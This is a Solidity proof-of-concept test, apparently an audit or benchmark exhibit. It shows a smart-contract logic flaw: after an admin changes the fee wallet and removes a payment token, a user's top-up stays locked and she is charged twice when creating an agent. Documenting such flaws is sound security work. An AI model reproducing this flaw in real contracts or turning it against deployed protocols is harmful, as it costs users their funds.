// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_511_L04_r1 is ExhibitHarness {
    address constant ALICE = address(0xA11CE);
    address constant NEW_WALLET = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        address oldWallet = blueprint.feeCollectionWalletAddress();
        _victim(ALICE);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Setup: add payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Alice gets tokens and approves
        mockToken.mint(ALICE, 200e18);
        vm.prank(ALICE);
        mockToken.approve(address(blueprint), 200e18);

        // Alice tops up 100e18
        vm.prank(ALICE);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Admin recovery attempt: change fee wallet and remove payment address
        blueprint.setFeeCollectionWalletAddress(NEW_WALLET);
        blueprint.removePaymentAddress(address(mockToken));

        // Assert locked funds remain at old wallet and userTopUpMp unchanged
        assertEq(mockToken.balanceOf(oldWallet), 100e18, "old wallet should hold locked funds");
        assertEq(mockToken.balanceOf(NEW_WALLET), 0, "new wallet should have no funds");
        assertEq(blueprint.userTopUpMp(ALICE, address(mockToken)), 100e18, "top-up mapping unchanged");

        // Re-enable payment to test usage
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Alice creates agent; should use top-up if fixed, but on vulnerable code charges again
        bytes32 pid = keccak256("test-project");
        vm.prank(ALICE);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        // Harmful outcome: Alice paid twice, top-up still locked
        assertEq(mockToken.balanceOf(ALICE), 0, "Alice should have paid twice (top-up not used)");
        assertEq(blueprint.userTopUpMp(ALICE, address(mockToken)), 100e18, "top-up still locked");
    }
}
